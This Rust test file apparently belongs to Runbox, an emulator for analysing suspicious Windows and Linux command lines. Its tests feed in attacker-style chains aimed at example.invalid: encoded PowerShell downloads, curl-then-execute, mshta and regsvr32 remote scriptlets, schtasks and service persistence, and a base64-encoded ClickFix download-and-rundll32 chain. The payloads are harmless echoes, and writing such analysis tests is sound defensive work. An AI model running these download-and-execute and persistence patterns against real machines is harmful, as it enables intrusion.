use super::*;

#[test]
fn dispatches_encoded_powershell_without_host_execution() {
    let script = "Invoke-WebRequest 'https://example.invalid/payload'";
    let utf16 = script
        .encode_utf16()
        .flat_map(u16::to_le_bytes)
        .collect::<Vec<_>>();
    let encoded = base64::engine::general_purpose::STANDARD.encode(utf16);
    let mut runbox = Runbox::default();

    let result = runbox
        .emulate(RunboxInput::RawCommand(format!(
            "powershell.exe -NoProfile -EncodedCommand {encoded}"
        )))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::NetworkIntent));
    assert!(result
        .snapshot
        .artifacts
        .iter()
        .any(|artifact| artifact.name == "encoded-command.ps1"));
}

#[test]
fn attempted_native_execution_is_inspected_but_never_run() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .write_file("/tmp/curl", &minimal_elf64(), false, Engine::Runbox, 0)
        .unwrap();
    runbox
        .host_mut()
        .register_executable("/tmp/curl", Engine::Runbox, 0)
        .unwrap();

    let result = runbox
        .emulate(RunboxInput::LinuxShellScript("/tmp/curl".into()))
        .unwrap();

    assert_eq!(result.snapshot.binary_inspections.len(), 1);
    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Unsupported
            && event
                .message
                .contains("native binary execution intentionally not performed")
    }));
}

#[test]
fn powershell_process_launch_surfaces_return_synchronous_output() {
    let mut runbox = Runbox::default();
    let mut emulator = PowerShellEmulator::new();

    emulator
        .emulate(
            r"
& 'cmd.exe' '/c' 'echo invocation-output'
$started = Start-Process -FilePath 'cmd.exe' -ArgumentList '/c echo start-output'
Write-Output $started.StandardOutput
$dotnet = [Diagnostics.Process]::Start('cmd.exe', '/c echo dotnet-output')
Write-Output $dotnet.StandardOutput
",
            &mut runbox,
            0,
        )
        .unwrap();

    assert_eq!(
        emulator.drain_stdout(),
        ["invocation-output", "start-output", "dotnet-output"]
    );
}

#[test]
fn powershell_parent_retains_native_cmd_stderr() {
    let mut runbox = Runbox::default();
    let mut emulator = PowerShellEmulator::new();

    emulator
        .emulate(r"cmd.exe /c type C:\missing.txt", &mut runbox, 0)
        .unwrap();

    assert!(emulator
        .drain_stderr()
        .iter()
        .any(|line| line.contains("cannot find the file")));
}

#[test]
fn powershell_stream_reader_preserves_cursor_after_memory_exhaustion() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_accounted_memory_bytes: Some(5),
        ..AnalysisLimits::default()
    });
    let mut emulator = PowerShellEmulator::new();
    let stream = emulator
        .emulate(
            "$s = [IO.MemoryStream]::new([byte[]](255, 65)); $r = [IO.StreamReader]::new($s); $s",
            &mut runbox,
            0,
        )
        .unwrap()
        .last_value
        .unwrap();
    let result = emulator.emulate("$r.ReadToEnd()", &mut runbox, 0);
    assert!(matches!(
        result,
        Err(powershell_emulator::PowerShellError::Host(
            emulator_core::HostError::MemoryLimit
        ))
    ));
    let serialized = serde_json::to_value(stream).unwrap();
    assert_eq!(serialized["value"]["Position"]["value"], 0);
}

#[test]
fn cmd_writes_to_virtual_files_and_dispatches_children() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "echo harmless>C:\Temp\a.txt & powershell -Command Write-Output safe""#
                .into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .virtual_files
        .iter()
        .any(|file| file.path.ends_with(r"\temp\a.txt")));
    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Output
            && event.data.get("value").is_some_and(|value| value == "safe")
    }));
}

#[test]
fn models_mshta_javascript_shell_run() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"mshta.exe "javascript:new ActiveXObject('WScript.Shell').Run('powershell -Command Write-Output safe');close()""#
                .into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::ProcessIntent));
}

#[test]
fn downloader_utilities_consume_synthetic_responses() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/tool.bin",
        NetworkResponse::text("fixture"),
    );

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            "curl.exe -o C:\\Temp\\tool.bin https://example.invalid/tool.bin".into(),
        ))
        .unwrap();

    assert!(result.snapshot.virtual_files.iter().any(|file| {
        file.path.ends_with(r"\temp\tool.bin") && file.text.as_deref() == Some("fixture")
    }));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::NetworkIntent));
}

#[test]
fn cmd_delayed_expansion_and_redirection_use_the_shared_host() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /v:on /c "set NAME=safe & echo !NAME!>C:\Temp\name.txt""#.into(),
        ))
        .unwrap();

    assert!(result.snapshot.virtual_files.iter().any(|file| {
        file.path.ends_with(r"\temp\name.txt") && file.text.as_deref() == Some("safe\r\n")
    }));
}

#[test]
fn cmd_download_then_powershell_file_executes_in_order() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/stage.ps1",
        NetworkResponse::text("Write-Output 'downloaded stage'"),
    );

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "curl.exe -o C:\Temp\stage.ps1 https://example.invalid/stage.ps1 && powershell.exe -File C:\Temp\stage.ps1""#
                .into(),
        ))
        .unwrap();

    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Output
            && event
                .data
                .get("value")
                .is_some_and(|value| value == "downloaded stage")
    }));
    assert!(result.snapshot.virtual_files.iter().any(|file| {
        file.path.ends_with(r"\temp\stage.ps1")
            && file
                .text
                .as_deref()
                .is_some_and(|text| text.contains("Write-Output"))
    }));
}

#[test]
fn batch_file_association_preserves_arguments_and_subroutines() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .write_file(
            r"C:\Temp\stage.cmd",
            b"@echo off\r\ncall :show %1\r\ngoto :eof\r\n:show\r\necho argument=%1\r\nexit /b 0\r\n",
            false,
            Engine::Runbox,
            0,
        )
        .unwrap();

    let result = runbox
        .emulate(RunboxInput::RawCommand(r"C:\Temp\stage.cmd safe".into()))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message == "argument=safe" }));
}

#[test]
fn cmd_pipeline_filters_virtual_file_content() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "(echo alpha&echo beta-123&echo gamma-456)>C:\Temp\data.txt && type C:\Temp\data.txt | findstr [0-9]""#
                .into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message.contains("beta-123") }));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message.contains("gamma-456") }));
}

#[test]
fn cmd_for_f_consumes_synchronous_powershell_output() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "for /f %A in ('powershell.exe -Command \"Write-Output token-123\"') do echo value=%A""#
                .into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message == "value=token-123" }));
}

#[test]
fn cmd_uses_external_exit_codes_for_conditional_chaining() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "missing-tool.exe && echo unexpected || echo fallback""#.into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message == "fallback" }));
    assert!(!result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message == "unexpected" }));
}

#[test]
fn copy_utility_propagates_source_read_limits() {
    for (program, source) in [
        ("xcopy", r"C:\Src"),
        ("xcopy", r"C:\Src\input"),
        ("robocopy", r"C:\Src"),
        ("robocopy", r"C:\Src\input"),
    ] {
        for scheduled in [false, true] {
            for spare in [3, 4] {
                let mut runbox = Runbox::new(AnalysisLimits {
                    max_accounted_memory_bytes: Some(spare),
                    ..AnalysisLimits::default()
                });
                runbox
                    .host_mut()
                    .add_virtual_file(r"C:\Src\input", b"data")
                    .unwrap();
                let intent = ProcessIntent {
                    program: program.into(),
                    args: vec![source.into(), r"C:\out".into()],
                    command_line: "xcopy test".into(),
                    origin: "test".into(),
                    depth: 0,
                    stdin: Vec::new(),
                    current_directory: r"C:\".into(),
                    causes: Vec::new(),
                };
                let result = if scheduled {
                    runbox.process_intent(intent).unwrap();
                    runbox
                        .run_next_process_slice()
                        .map(|slice| slice.unwrap().result.unwrap())
                        .map_err(|error| {
                            matches!(
                                error,
                                RunboxError::Host(emulator_core::HostError::MemoryLimit)
                            )
                        })
                } else {
                    runbox
                        .process_request(intent)
                        .map(|result| result.unwrap())
                        .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
                };
                if spare == 3 {
                    assert!(result.unwrap_err(), "{source} scheduled={scheduled}");
                    assert!(runbox.host().virtual_file(r"C:\out").is_none());
                } else {
                    assert_eq!(result.unwrap().exit_code, i32::from(program == "robocopy"));
                    let destination = if source.ends_with("input") {
                        r"C:\out"
                    } else {
                        r"C:\out\input"
                    };
                    assert_eq!(
                        runbox.host().virtual_file(destination),
                        Some(b"data".as_slice())
                    );
                }
                assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
            }
        }
    }
}

#[test]
fn xcopy_preserves_named_file_streams() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\src\file", b"base")
        .unwrap();
    runbox
        .host_mut()
        .set_alternate_stream(
            r"C:\src\file",
            "Zone.Identifier",
            b"stream",
            Engine::Runbox,
            0,
        )
        .unwrap();
    let result = runbox
        .process_request(ProcessIntent {
            program: "xcopy".into(),
            args: vec![r"C:\src".into(), r"C:\dest".into(), "/E".into()],
            command_line: "xcopy".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 0);
    assert_eq!(
        runbox
            .host_mut()
            .read_alternate_stream(r"C:\dest\file", "zone.identifier")
            .unwrap(),
        Some(b"stream".to_vec())
    );
}

#[test]
fn robocopy_preserves_file_streams_and_honors_skip_flag() {
    for (options, expected) in [
        (vec![], true),
        (vec!["/COPY:DATX"], false),
        (vec!["/COPY:DATX", "/B"], true),
    ] {
        let mut runbox = Runbox::default();
        runbox
            .host_mut()
            .add_virtual_file(r"C:\src\file", b"base")
            .unwrap();
        runbox
            .host_mut()
            .set_alternate_stream(
                r"C:\src\file",
                "Zone.Identifier",
                b"stream",
                Engine::Runbox,
                0,
            )
            .unwrap();
        let mut args = vec![r"C:\src".into(), r"C:\dest".into()];
        args.extend(options.into_iter().map(str::to_owned));
        let result = runbox
            .process_request(ProcessIntent {
                program: "robocopy".into(),
                args,
                command_line: "robocopy".into(),
                origin: "test".into(),
                depth: 0,
                stdin: Vec::new(),
                current_directory: r"C:\".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_eq!(result.exit_code, 1);
        assert_eq!(
            runbox
                .host_mut()
                .read_alternate_stream(r"C:\dest\file", "zone.identifier")
                .unwrap(),
            expected.then(|| b"stream".to_vec())
        );
    }
}

#[test]
fn runbox_models_xcopy_as_an_external_utility() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .write_file(
            r"C:\Users\analysis\source.txt",
            b"safe",
            false,
            Engine::Runbox,
            0,
        )
        .unwrap();

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "xcopy source.txt copied.txt && type copied.txt""#.into(),
        ))
        .unwrap();

    assert!(result.snapshot.virtual_files.iter().any(|file| {
        file.path.ends_with(r"\users\analysis\copied.txt") && file.text.as_deref() == Some("safe")
    }));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Output && event.message == "safe"));
}

#[test]
fn schtasks_create_and_run_dispatches_the_registered_command() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "schtasks /create /tn SafeTask /tr \"cmd.exe /c echo scheduled\" /sc onlogon && schtasks /run /tn SafeTask""#
                .into(),
        ))
        .unwrap();

    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::RegistryWrite
            && event
                .message
                .to_ascii_lowercase()
                .contains("scheduledtasks")
    }));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Output && event.message == "scheduled"));
}

#[test]
fn service_creation_and_start_dispatches_the_binary_path() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "sc create SafeSvc binPath= \"cmd.exe /c echo service-started\" && sc start SafeSvc""#
                .into(),
        ))
        .unwrap();

    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::RegistryWrite
            && event
                .message
                .to_ascii_lowercase()
                .contains(r"services\safesvc")
    }));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message == "service-started" }));
}

#[test]
fn netsh_and_cmdkey_write_only_redacted_virtual_state() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "netsh advfirewall firewall add rule name=SafeRule dir=in action=allow && cmdkey /add:example.invalid /user:tester /pass:secret""#
                .into(),
        ))
        .unwrap();

    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::RegistryWrite
            && event.message.to_ascii_lowercase().contains("firewall")
    }));
    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::RegistryWrite
            && event.data.get("value").is_some_and(|value| {
                value.contains("PASSWORD=<redacted>") && !value.contains("secret")
            })
    }));
}

#[test]
fn wmic_process_create_returns_child_output_synchronously() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"cmd.exe /c "wmic process call create \"cmd.exe /c echo wmic-started\" | findstr ReturnValue""#
                .into(),
        ))
        .unwrap();

    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Output && event.message.contains("ReturnValue = 0")
    }));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Output && event.message == "wmic-started"));
}

#[test]
fn msiexec_records_remote_package_without_installing_it() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/safe.msi",
        NetworkResponse {
            status: 200,
            headers: BTreeMap::default(),
            body: b"synthetic-msi".to_vec(),
        },
    );

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            "msiexec.exe /i https://example.invalid/safe.msi /quiet".into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .artifacts
        .iter()
        .any(|artifact| artifact.name == "installer.msi"));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Unsupported
            && event.message.contains("MSI installation was blocked")));
}

#[test]
fn remote_hta_executes_jscript_and_dispatches_powershell() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/stage.hta",
        NetworkResponse::text(
            r#"<html><script>
var shell = new ActiveXObject("WScript.Shell");
shell.Run("powershell.exe -Command Write-Output 'hta-stage'");
</script></html>"#,
        ),
    );

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            "mshta.exe https://example.invalid/stage.hta".into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .artifacts
        .iter()
        .any(|artifact| artifact.name == "remote.hta"));
    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Output
            && event
                .data
                .get("value")
                .is_some_and(|value| value == "hta-stage")
    }));
}

#[test]
fn remote_regsvr32_scriptlet_dispatches_child_processes() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/stage.sct",
        NetworkResponse::text(
            r#"<scriptlet><registration><script language="JScript">
var shell = new ActiveXObject("WScript.Shell");
shell.Run("cmd.exe /c echo scriptlet-stage");
</script></registration></scriptlet>"#,
        ),
    );

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            "regsvr32.exe /s /n /u /i:https://example.invalid/stage.sct scrobj.dll".into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .artifacts
        .iter()
        .any(|artifact| artifact.name == "remote.sct"));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Output && event.message == "scriptlet-stage"));
}

#[test]
fn vbscript_downloads_into_adodb_stream_and_saves_a_virtual_file() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/payload.bin",
        NetworkResponse {
            status: 200,
            headers: BTreeMap::default(),
            body: b"synthetic-payload".to_vec(),
        },
    );
    runbox
        .host_mut()
        .write_file(
            r"C:\Temp\download.vbs",
            br#"Dim request, stream
Set request = CreateObject("MSXML2.XMLHTTP")
request.Open "GET", "https://example.invalid/payload.bin", False
request.Send
Set stream = CreateObject("ADODB.Stream")
stream.Type = 1
stream.Open
stream.Write request.ResponseBody
stream.SaveToFile "C:\Temp\payload.bin", 2
"#,
            false,
            Engine::Runbox,
            0,
        )
        .unwrap();

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r"cscript.exe //nologo C:\Temp\download.vbs".into(),
        ))
        .unwrap();

    assert!(
        result.snapshot.virtual_files.iter().any(|file| {
            file.path.ends_with(r"\temp\payload.bin")
                && file.text.as_deref() == Some("synthetic-payload")
        }),
        "{:?}",
        result.snapshot.virtual_files
    );
}

#[test]
fn wscript_exec_exposes_synchronous_stdout_and_status() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .write_file(
            r"C:\Temp\exec.js",
            br#"
var shell = new ActiveXObject("WScript.Shell");
var child = shell.Exec("cmd.exe /c echo captured-output");
WScript.Echo(child.Status);
WScript.Echo(child.StdOut.ReadAll());
WScript.Echo(child.StdOut.AtEndOfStream);
"#,
            false,
            Engine::Runbox,
            0,
        )
        .unwrap();

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r"cscript.exe //nologo C:\Temp\exec.js".into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Output && event.message == "captured-output"));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Output && event.message == "1"));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Output && event.message == "true"));
}

#[test]
fn wscript_run_wait_returns_the_child_exit_code() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .write_file(
            r"C:\Temp\wait.js",
            br#"
var shell = new ActiveXObject("WScript.Shell");
WScript.Echo(shell.Run("cmd.exe /c exit /b 7", 0, true));
"#,
            false,
            Engine::Runbox,
            0,
        )
        .unwrap();

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r"cscript.exe //nologo C:\Temp\wait.js".into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Output && event.message == "7"));
}

#[test]
fn msbuild_exec_tasks_dispatch_child_commands() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .write_file(
            r"C:\Temp\safe.proj",
            br#"<Project><Target Name="Safe"><Exec Command="cmd.exe /c echo msbuild-stage" /></Target></Project>"#,
            false,
            Engine::Runbox,
            0,
        )
        .unwrap();

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r"msbuild.exe C:\Temp\safe.proj".into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Output && event.message == "msbuild-stage"));
}

#[test]
fn cmstp_dispatches_run_pre_setup_commands() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .write_file(
            r"C:\Temp\safe.inf",
            br"[DefaultInstall]
RunPreSetupCommands=SafeCommands
[SafeCommands]
cmd.exe /c echo cmstp-stage
",
            false,
            Engine::Runbox,
            0,
        )
        .unwrap();

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r"cmstp.exe /s C:\Temp\safe.inf".into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Output && event.message == "cmstp-stage"));
}

#[test]
fn forfiles_substitutes_virtual_file_metadata() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .write_file(r"C:\Temp\one.txt", b"one", false, Engine::Runbox, 0)
        .unwrap();
    runbox
        .host_mut()
        .write_file(r"C:\Temp\two.bin", b"two", false, Engine::Runbox, 0)
        .unwrap();

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"forfiles.exe /P C:\Temp /M *.txt /C "cmd.exe /c echo @file""#.into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Output && event.message == "one.txt"));
    assert!(!result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Output && event.message.contains("two.bin")));
}

#[test]
fn forfiles_reads_file_size_without_materializing_contents() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_accounted_memory_bytes: Some(2048),
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file(r"C:\Temp\large.txt", &vec![b'x'; 4096])
        .unwrap();

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"forfiles.exe /P C:\Temp /M *.txt /C "cmd.exe /c echo @fsize""#.into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Output && event.message == "4096"));
    assert_eq!(result.snapshot.limits_reached, 0);
}

#[test]
fn installutil_and_control_only_inspect_virtual_pe_files() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .write_file(
            r"C:\Temp\safe.dll",
            b"MZ synthetic https://example.invalid/static",
            false,
            Engine::Runbox,
            0,
        )
        .unwrap();
    runbox
        .host_mut()
        .write_file(
            r"C:\Temp\safe.cpl",
            b"MZ synthetic control applet",
            false,
            Engine::Runbox,
            0,
        )
        .unwrap();

    let first = runbox
        .emulate(RunboxInput::RawCommand(
            r"installutil.exe C:\Temp\safe.dll".into(),
        ))
        .unwrap();
    assert!(first.snapshot.binary_inspections.iter().any(|record| {
        record.inspection.format == BinaryFormat::Pe
            && record
                .sources
                .iter()
                .any(|source| source.name.ends_with("safe.dll"))
    }));
    assert!(first.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Parse && event.message.contains("binary inspection")
    }));

    let second = runbox
        .emulate(RunboxInput::RawCommand(
            r"control.exe C:\Temp\safe.cpl".into(),
        ))
        .unwrap();
    assert!(second.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Unsupported
            && event.message.contains("Control Panel applet exports")
    }));
}

#[test]
fn run_dialog_expands_comspec_and_models_finger_output() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "FINGER",
        "finger://example.invalid/test",
        NetworkResponse::text(
            "header1\nheader2\nheader3\nheader4\nheader5\nheader6\nheader7\nheader8\ncmd.exe /c echo finger-stage",
        ),
    );

    let result = runbox
        .emulate(RunboxInput::RawCommand(
            r#"%COMSPEC% /c "for /f \"skip=8 delims=\" %h in ('finger test@example.invalid') do call %h""#
                .into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::NetworkIntent
            && event.message.contains("finger://example.invalid/test")));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.kind == EventKind::Output && event.message == "finger-stage"));
}

#[test]
fn headless_conhost_dispatches_the_nested_clickfix_chain() {
    // Defanged: c[o]n[h]o[s]t[.]exe --headless c[m]d /c "... c[u]rl hXXps[:]//example[.]invalid/... t[a]r ... r[u]n[d]l[l]32 ..."
    let command = String::from_utf8(
        base64::engine::general_purpose::STANDARD
            .decode("IkM6XFdpbmRvd3NcU3lzdGVtMzJcY29uaG9zdC5leGUiIC0taGVhZGxlc3MgY21kIC9jICJta2RpciBDOlxVc2Vyc1xQdWJsaWNcc3RhZ2UgJiBjdXJsLmV4ZSAtbyBDOlxVc2Vyc1xQdWJsaWNcc3RhZ2VccGF5bG9hZC56aXAgaHR0cHM6Ly9leGFtcGxlLmludmFsaWQvcGF5bG9hZC56aXAgJiB0YXIuZXhlIC14ZiBDOlxVc2Vyc1xQdWJsaWNcc3RhZ2VccGF5bG9hZC56aXAgLUMgQzpcVXNlcnNcUHVibGljXHN0YWdlICYgcnVuZGxsMzIuZXhlIEM6XFVzZXJzXFB1YmxpY1xzdGFnZVxwYXlsb2FkLmRsbCxTdGFydCI=")
            .unwrap(),
    )
    .unwrap();
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/payload.zip",
        NetworkResponse::text(""),
    );

    let result = runbox.emulate(RunboxInput::RawCommand(command)).unwrap();

    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::NetworkIntent
            && event
                .message
                .contains("https://example.invalid/payload.zip")
    }));
    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::FileWrite
            && event.message.ends_with(r"\users\public\stage\payload.zip")
    }));
    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Command
            && event
                .message
                .contains("dispatching virtual executable rundll32.exe")
    }));
    assert!(!result
        .snapshot
        .trace
        .iter()
        .any(|event| event.message == "unsupported executable: conhost.exe"));
}
